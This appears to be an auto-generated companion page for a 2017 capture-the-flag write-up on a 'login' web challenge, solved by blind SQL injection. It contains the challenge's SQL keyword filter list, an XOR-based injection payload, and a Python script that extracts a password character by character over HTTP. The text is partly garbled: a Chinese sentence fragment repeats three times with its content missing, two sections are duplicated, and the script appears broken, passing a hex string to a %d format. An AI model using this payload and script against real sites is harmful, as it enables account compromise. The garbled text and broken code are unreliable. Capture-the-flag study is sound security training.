# login

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6298B05658CD313F`
> Repository: susers/Writeups
> Original path: 2017/EIS/Web/login.md
> Source: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2017/EIS/Web/login.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2017
**Difficulty:** 

## Description

Public 2017 write-up for login.

## Concept

Reproduce the documented solution for login and recover the flag.

## Objective

Reproduce the documented solution for login and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- writeup
- writeup (command 2)
- writeup (command 3)

## Tools

python

## Phases

### analysis: writeup

这道题的过滤规则为： 使用的payload为： 盲注脚本：

Documented artifact:
mid|substr|\s|and|select|from|where|union|join|sleep|benchmark|rollup|limit|like|rlike|regxp

### analysis: writeup (command 2)

这道题的过滤规则为： 使用的payload为： 盲注脚本：

Documented artifact:
admin'^(left(pwd,%d)=%d)^'

### analysis: writeup (command 3)

这道题的过滤规则为： 使用的payload为： 盲注脚本：

```python
#coding=utf-8
import urllib2
import urllib

t=""
for i in range(1,500):
    for j in range(28,128):
        params={"uname":"admin'^(left(pwd,%d)=%d)^'"%(i,"0x"+(t+chr(j)).encode('hex')),"pwd":"xxxxx"}
        url="地址?"+urllib.urlencode(params)
        print url
        ans=urllib2.urlopen(url).read()
        #print ans
        #print chr(j)
        if "no such user!" in ans:
            t+=chr(j)
            print t
            break
    print "a loop"
```

## Source

- Repository: `susers/Writeups`
- Path: `2017/EIS/Web/login.md`
- Commit: `2b7977525e55889777895ac24b38ec87ca923d70`
- URL: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2017/EIS/Web/login.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
